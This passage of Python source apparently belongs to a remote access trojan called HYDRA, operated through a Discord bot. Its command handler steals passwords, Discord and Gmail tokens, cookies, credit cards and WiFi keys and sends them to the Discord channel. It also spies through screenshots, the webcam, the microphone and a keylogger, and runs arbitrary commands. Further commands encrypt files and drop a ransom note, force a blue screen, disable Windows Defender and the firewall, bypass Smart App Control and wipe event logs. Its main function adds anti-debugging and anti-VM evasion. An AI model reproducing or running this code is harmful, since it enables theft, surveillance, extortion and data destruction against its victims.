                await message.channel.send("❌ No Discord tokens found!")
        
        elif command == "gmail" or command == "gmail_tokens":
            await message.channel.send("📧 Stealing Gmail tokens...")
            
            tokens = steal_gmail_tokens_advanced()
            if tokens:
                result = "**📧 GMAIL TOKENS**\n\n"
                for token in tokens[:20]:
                    result += f"`{token}`\n"
                
                if len(result) > 1900:
                    filename = f"gmail_tokens_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(result)
                    await message.channel.send(file=discord.File(filename))
                    os.remove(filename)
                else:
                    await message.channel.send(result)
                
                await message.channel.send(f"✅ Total: **{len(tokens)}** Gmail tokens stolen!")
            else:
                await message.channel.send("❌ No Gmail tokens found!")
        
        elif command == "cookies" or command == "all_cookies":
            await message.channel.send("🍪 Stealing ALL cookies from ALL browsers...")
            await message.channel.send("⏳ Please wait...")
            
            cookies = steal_all_cookies()
            if cookies:
                result = "**🍪 ALL COOKIES FOUND!**\n\n"
                for c in cookies[:10]:
                    result += f"🔹 **[ {c['browser']} ] {c['host']}**\n"
                    result += f"   Name: {c['name']}\n"
                    result += f"   Value: {c['value'][:100]}...\n\n"
                
                await message.channel.send(result[:1900])
                await message.channel.send(f"✅ Total: **{len(cookies)}** cookies stolen!")
            else:
                await message.channel.send("❌ No cookies found!")
        
        elif command == "all_creds" or command == "steal_all":
            await message.channel.send("💀 Stealing EVERYTHING...")
            await message.channel.send("⏳ This will take 1-2 minutes...")
            
            # Steal passwords
            await message.channel.send("🔑 Stealing passwords...")
            passwords = steal_all_passwords()
            
            # Steal Discord tokens
            await message.channel.send("🎮 Stealing Discord tokens...")
            discord_tokens = steal_discord_tokens_advanced()
            
            # Steal Gmail tokens
            await message.channel.send("📧 Stealing Gmail tokens...")
            gmail_tokens = steal_gmail_tokens_advanced()
            
            # Steal cookies
            await message.channel.send("🍪 Stealing cookies...")
            cookies = steal_all_cookies()
            
            # Create summary
            summary = f"""
**💀 ALL CREDENTIALS STOLEN!**

**Summary:**
🔑 Passwords: {len(passwords)}
🎮 Discord Tokens: {len(discord_tokens)}
📧 Gmail Tokens: {len(gmail_tokens)}
🍪 Cookies: {len(cookies)}

**Use individual commands for details:**
`!passwords` - See all passwords
`!discord` - See all Discord tokens
`!gmail` - See all Gmail tokens
`!cookies` - See all cookies
"""
            await message.channel.send(summary)
        
        elif command == "creditcards":
            await message.channel.send("💳 Stealing credit cards...")
            data = steal_chrome_all()
            if data.get("credit_cards"):
                result = "**💳 CREDIT CARDS**\n"
                for c in data["credit_cards"]:
                    result += f"🔹 {c['name']}\n   💳 {c['number']}\n   📅 {c['month']}/{c['year']}\n\n"
                await message.channel.send(result[:1900])
            else:
                await message.channel.send("❌ No credit cards found")
        
        elif command == "wifipass":
            await message.channel.send("📡 Getting WiFi passwords...")
            passwords = get_wifi_passwords()
            if passwords:
                result = "**📡 WIFI PASSWORDS**\n" + "\n".join([f"🔹 {p['ssid']}: {p['password']}" for p in passwords])
                await message.channel.send(result[:1900])
            else:
                await message.channel.send("❌ No WiFi passwords found")
        
        elif command == "clipboard":
            data = get_clipboard()
            await message.channel.send(f"📋 Clipboard: ```\n{data}\n```")
        
        elif command == "setclip":
            if args:
                result = set_clipboard(" ".join(args))
                await message.channel.send(result)
            else:
                await message.channel.send("❌ Specify text")
        
        # ============ MONITORING ============
        elif command == "ss" or command == "screenshot":
            await message.channel.send("📸 Taking screenshot...")
            path = take_screenshot()
            if path and os.path.exists(path):
                await message.channel.send(file=discord.File(path))
                os.remove(path)
            else:
                await message.channel.send("❌ Failed")
        
        elif command == "record":
            duration = int(args[0]) if args and args[0].isdigit() else 10
            await message.channel.send(f"🎥 Recording screen ({duration}s)...")
            path = record_screen(duration)
            if path and os.path.exists(path):
                await message.channel.send(file=discord.File(path))
                os.remove(path)
            else:
                await message.channel.send("❌ Failed")
        
        elif command == "webcam":
            await message.channel.send("📷 Taking webcam picture...")
            path = take_webcam()
            if path and os.path.exists(path):
                await message.channel.send(file=discord.File(path))
                os.remove(path)
            else:
                await message.channel.send("❌ Failed")
        
        elif command == "mic":
            duration = int(args[0]) if args and args[0].isdigit() else 5
            await message.channel.send(f"🎤 Recording audio ({duration}s)...")
            path = record_mic(duration)
            if path and os.path.exists(path):
                await message.channel.send(file=discord.File(path))
                os.remove(path)
            else:
                await message.channel.send("❌ Failed")
        
        elif command == "keylog_start":
            if start_keylogger():
                await message.channel.send("✅ Keylogger started")
            else:
                await message.channel.send("❌ Failed")
        
        elif command == "keylog_stop":
            stop_keylogger()
            await message.channel.send("✅ Keylogger stopped")
        
        elif command == "keylog_get":
            if not keylogger_active:
                await message.channel.send("⚠️ Keylogger not running")
            else:
                log = get_keylog()
                await message.channel.send(f"```\n{log[:1900]}\n```" if log else "📝 No logs")
        
        elif command == "ps":
            processes = get_processes()
            result = "**📊 PROCESSES**\n"
            for p in processes[:30]:
                result += f"🔹 PID:{p['pid']} {p['name']} CPU:{p['cpu_percent']:.1f}% MEM:{p['memory_percent']:.1f}%\n"
            await message.channel.send(result[:1900])
        
        elif command == "kill":
            if args:
                result = kill_process(int(args[0]))
                await message.channel.send(result)
            else:
                await message.channel.send("❌ Specify PID")
        
        # ============ FILES ============
        elif command == "ls":
            path = args[0] if args else "."
            result = list_files(path)
            await message.channel.send(f"```\n{result[:1900]}\n```")
        
        elif command == "cd":
            if args:
                try:
                    os.chdir(args[0])
                    await message.channel.send(f"✅ Now in: {os.getcwd()}")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send(f"📂 {os.getcwd()}")
        
        elif command == "cat":
            if args:
                content = read_file(args[0])
                await message.channel.send(f"```\n{content[:1900]}\n```")
            else:
                await message.channel.send("❌ Specify file")
        
        elif command == "dl" or command == "download":
            if args:
                path = download_file(args[0])
                if path:
                    await message.channel.send(file=discord.File(path))
                else:
                    await message.channel.send("❌ File not found")
            else:
                await message.channel.send("❌ Specify file")
        
        elif command == "upload":
            if args:
                result = upload_file_url(args[0])
                await message.channel.send(result)
            else:
                await message.channel.send("❌ Specify URL")
        
        elif command == "zip":
            if args:
                try:
                    zip_path = f"{args[0]}.zip"
                    with ZipFile(zip_path, 'w') as zipf:
                        for root, dirs, files in os.walk(args[0]):
                            for file in files:
                                zipf.write(os.path.join(root, file))
                    await message.channel.send(file=discord.File(zip_path))
                    os.remove(zip_path)
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify folder")
        
        elif command == "delete":
            if args:
                try:
                    os.remove(args[0])
                    await message.channel.send("✅ Deleted")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify file")
        
        elif command == "move":
            if len(args) >= 2:
                try:
                    shutil.move(args[0], args[1])
                    await message.channel.send("✅ Moved")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify src dst")
        
        elif command == "copy":
            if len(args) >= 2:
                try:
                    shutil.copy2(args[0], args[1])
                    await message.channel.send("✅ Copied")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify src dst")
        
        elif command == "mkdir":
            if args:
                try:
                    os.makedirs(args[0])
                    await message.channel.send("✅ Created")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify name")
        
        elif command == "rmdir":
            if args:
                try:
                    os.rmdir(args[0])
                    await message.channel.send("✅ Removed")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify name")
        
        # ============ SYSTEM ============
        elif command == "run":
            if args:
                result = execute_cmd(" ".join(args))
                await message.channel.send(f"```\n{result[:1900]}\n```")
            else:
                await message.channel.send("❌ Specify command")
        
        elif command == "geo":
            data = get_geolocation()
            if "error" in data:
                await message.channel.send("❌ Failed")
            else:
                embed = discord.Embed(title="📍 Geolocation", color=0x00ff00)
                for key, value in data.items():
                    embed.add_field(name=key.capitalize(), value=str(value), inline=True)
                await message.channel.send(embed=embed)
        
        elif command == "sysinfo":
            info = get_system_info()
            await message.channel.send(f"```\n{json.dumps(info, indent=2)[:1900]}\n```")
        
        elif command == "software":
            await message.channel.send("📦 Fetching software...")
            software = get_installed_software()
            if software:
                result = "**📦 INSTALLED SOFTWARE**\n" + "\n".join(software[:50])
                await message.channel.send(result[:1900])
            else:
                await message.channel.send("❌ None found")
        
        elif command == "env":
            env = os.environ
            result = "**📋 ENVIRONMENT VARIABLES**\n" + "\n".join([f"{k}={v}" for k,v in list(env.items())[:30]])
            await message.channel.send(result[:1900])
        
        elif command == "whoami":
            await message.channel.send(f"👤 {getpass.getuser()}")
        
        elif command == "hostname":
            await message.channel.send(f"🖥️ {socket.gethostname()}")
        
        elif command == "ip":
            await message.channel.send(f"🌐 {requests.get('https://api.ipify.org').text}")
        
        elif command == "ping":
            if args:
                result = execute_cmd(f"ping {args[0]} -n 4")
                await message.channel.send(f"```\n{result[:1900]}\n```")
            else:
                await message.channel.send("❌ Specify host")
        
        elif command == "netstat":
            result = execute_cmd("netstat -an")
            await message.channel.send(f"```\n{result[:1900]}\n```")
        
        # ============ MALWARE ============
        elif command == "encrypt":
            if args:
                await message.channel.send("🔐 Encrypting...")
                try:
                    key = hashlib.sha256(str(time.time()).encode()).hexdigest()
                    for root, dirs, files in os.walk(args[0]):
                        for file in files:
                            path = os.path.join(root, file)
                            with open(path, 'rb') as f:
                                data = f.read()
                            encrypted = base64.b64encode(data)
                            with open(path + '.enc', 'wb') as f:
                                f.write(encrypted)
                            os.remove(path)
                    await message.channel.send("✅ Encrypted")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify path")
        
        elif command == "decrypt":
            if args:
                await message.channel.send("🔓 Decrypting...")
                try:
                    for file in os.listdir(args[0]):
                        if file.endswith('.enc'):
                            path = os.path.join(args[0], file)
                            with open(path, 'rb') as f:
                                data = f.read()
                            decrypted = base64.b64decode(data)
                            with open(path.replace('.enc', ''), 'wb') as f:
                                f.write(decrypted)
                            os.remove(path)
                    await message.channel.send("✅ Decrypted")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify path")
        
        elif command == "ransom":
            message_text = " ".join(args) if args else "Your files have been encrypted. Pay $500 in Bitcoin."
            try:
                with open(os.path.expanduser("~/Desktop/README_RANSOM.txt"), 'w') as f:
                    f.write("="*60 + "\n")
                    f.write("🔴 YOUR FILES HAVE BEEN ENCRYPTED!\n")
                    f.write("="*60 + "\n\n")
                    f.write(message_text + "\n\n")
                    f.write("="*60 + "\n")
                    f.write("DO NOT attempt to decrypt yourself.\n")
                    f.write("Contact the attacker for decryption.\n")
                    f.write("="*60 + "\n")
                await message.channel.send("✅ Ransom note created on Desktop!")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "lock":
            try:
                ctypes.windll.user32.LockWorkStation()
                await message.channel.send("🔒 Screen locked")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "bluescreen":
            await message.channel.send("💀 Initiating BSOD...")
            try:
                import ctypes
                ntdll = ctypes.windll.ntdll
                ntdll.RtlSetProcessIsCritical(1, 0, 0)
                os._exit(0)
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "safemode":
            await message.channel.send("🔄 Booting to safe mode...")
            try:
                os.system("bcdedit /set {default} safeboot minimal")
                os.system("shutdown /r /t 5")
            except:
                await message.channel.send("❌ Failed")
        
        # ============ FUN COMMANDS ============
        elif command == "speak":
            if args:
                try:
                    import win32com.client
                    speaker = win32com.client.Dispatch("SAPI.SpVoice")
                    speaker.Speak(" ".join(args))
                    await message.channel.send("🔊 Speaking...")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify text")
        
        elif command == "popup":
            if args:
                try:
                    ctypes.windll.user32.MessageBoxW(0, " ".join(args), "Alert", 0)
                    await message.channel.send("✅ Popup shown")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify message")
        
        elif command == "mouse":
            if len(args) >= 2:
                try:
                    x, y = int(args[0]), int(args[1])
                    ctypes.windll.user32.SetCursorPos(x, y)
                    await message.channel.send(f"✅ Mouse moved to ({x}, {y})")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify x y")
        
        elif command == "click":
            try:
                ctypes.windll.user32.mouse_event(0x02, 0, 0, 0, 0)  # Left down
                time.sleep(0.1)
                ctypes.windll.user32.mouse_event(0x04, 0, 0, 0, 0)  # Left up
                await message.channel.send("✅ Clicked")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "type":
            if args:
                try:
                    import win32com.client
                    shell = win32com.client.Dispatch("WScript.Shell")
                    shell.SendKeys(" ".join(args))
                    await message.channel.send("✅ Typed text")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify text")
        
        elif command == "volume":
            if args:
                try:
                    volume = int(args[0])
                    if 0 <= volume <= 100:
                        # Use PowerShell to set volume
                        os.system(f'powershell -command "Set-DefaultAudioDeviceVolume -Volume {volume}"')
                        await message.channel.send(f"✅ Volume set to {volume}%")
                    else:
                        await message.channel.send("❌ Volume must be 0-100")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify volume (0-100)")
        
        elif command == "mute":
            try:
                os.system('powershell -command "Set-DefaultAudioDeviceVolume -Mute"')
                await message.channel.send("🔇 System muted")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "unmute":
            try:
                os.system('powershell -command "Set-DefaultAudioDeviceVolume -Unmute"')
                await message.channel.send("🔊 System unmuted")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "wallpaper":
            if args:
                try:
                    import ctypes
                    url = args[0]
                    response = requests.get(url)
                    path = os.path.join(tempfile.gettempdir(), "wallpaper.jpg")
                    with open(path, 'wb') as f:
                        f.write(response.content)
                    ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 3)
                    await message.channel.send("✅ Wallpaper changed")
                except:
                    await message.channel.send("❌ Failed")
            else:
                await message.channel.send("❌ Specify image URL")
        
        elif command == "calc":
            try:
                os.system("calc")
                await message.channel.send("✅ Calculator opened")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "notepad":
            try:
                os.system("notepad")
                await message.channel.send("✅ Notepad opened")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "cmd":
            try:
                os.system("cmd")
                await message.channel.send("✅ CMD opened")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "taskmgr":
            try:
                os.system("taskmgr")
                await message.channel.send("✅ Task Manager opened")
            except:
                await message.channel.send("❌ Failed")
        
        # ============ DEFENSE ============
        elif command == "avlist":
            await message.channel.send("🔍 Scanning for AVs...")
            avs = []
            try:
                av_programs = [
                    ("Windows Defender", "MSE"),
                    ("McAfee", "McAfee"),
                    ("Norton", "Norton"),
                    ("Kaspersky", "Kaspersky"),
                    ("Bitdefender", "Bitdefender"),
                    ("Avast", "Avast"),
                    ("AVG", "AVG"),
                    ("Malwarebytes", "Malwarebytes"),
                    ("ESET", "ESET"),
                    ("Sophos", "Sophos"),
                    ("Trend Micro", "Trend"),
                    ("CrowdStrike", "CrowdStrike"),
                    ("SentinelOne", "Sentinel"),
                    ("Carbon Black", "Carbon"),
                ]
                for name, pattern in av_programs:
                    for proc in psutil.process_iter(['name']):
                        if pattern.lower() in proc.info['name'].lower():
                            avs.append(name)
                            break
            except:
                pass
            if avs:
                await message.channel.send(f"🛡️ AVs Detected:\n" + "\n".join(avs))
            else:
                await message.channel.send("✅ No AVs detected")
        
        elif command == "disable_av":
            await message.channel.send("🛡️ Disabling AVs...")
            try:
                os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f')
                os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f')
                os.system('reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Signature Updates" /v DisableSignatureUpdate /t REG_DWORD /d 1 /f')
                os.system('netsh advfirewall set allprofiles state off')
                await message.channel.send("✅ AVs disabled")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "bypass_sac":
            await message.channel.send("🛡️ Bypassing Smart App Control...")
            try:
                os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SmartAppControl" /v SmartAppControl /t REG_DWORD /d 0 /f')
                os.system('reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SmartAppControl" /v IsEnabled /t REG_DWORD /d 0 /f')
                await message.channel.send("✅ Smart App Control disabled")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "clean":
            await message.channel.send("🧹 Cleaning traces...")
            try:
                os.system('wevtutil cl System')
                os.system('wevtutil cl Security')
                os.system('wevtutil cl Application')
                os.system('del /f /s /q %temp%\\*')
                os.system('del /f /s /q C:\\Windows\\Temp\\*')
                os.system('del /f /s /q C:\\Windows\\Prefetch\\*')
                await message.channel.send("✅ Traces cleaned")
            except:
                await message.channel.send("❌ Failed")
        
        elif command == "uninstall":
            await message.channel.send("🗑️ Uninstalling HYDRA...")
            try:
                os.system('reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v WindowsUpdate /f')
                os.system('reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" /v WindowsUpdate /f')
                os.system('schtasks /delete /tn "WindowsUpdate" /f')
                os.system('schtasks /delete /tn "WindowsUpdateHourly" /f')
                running = False
                os._exit(0)
            except:
                await message.channel.send("❌ Failed")
        
        else:
            await message.channel.send(f"❌ Unknown command: `!{command}`. Use `!help`")

# ============ MAIN ============
def main():
    # Anti-analysis
    if is_debugged() or anti_vm_check():
        time.sleep(300)
        return
    
    # Start keylogger silently
    start_keylogger()
    
    # Run Discord bot
    if discord:
        try:
            client = HydraClient()
            client.run(DISCORD_BOT_TOKEN)
        except Exception as e:
            print(f"Error: {e}")
    
    # Keep alive
    while running:
        time.sleep(1)

if __name__ == "__main__":
    main()
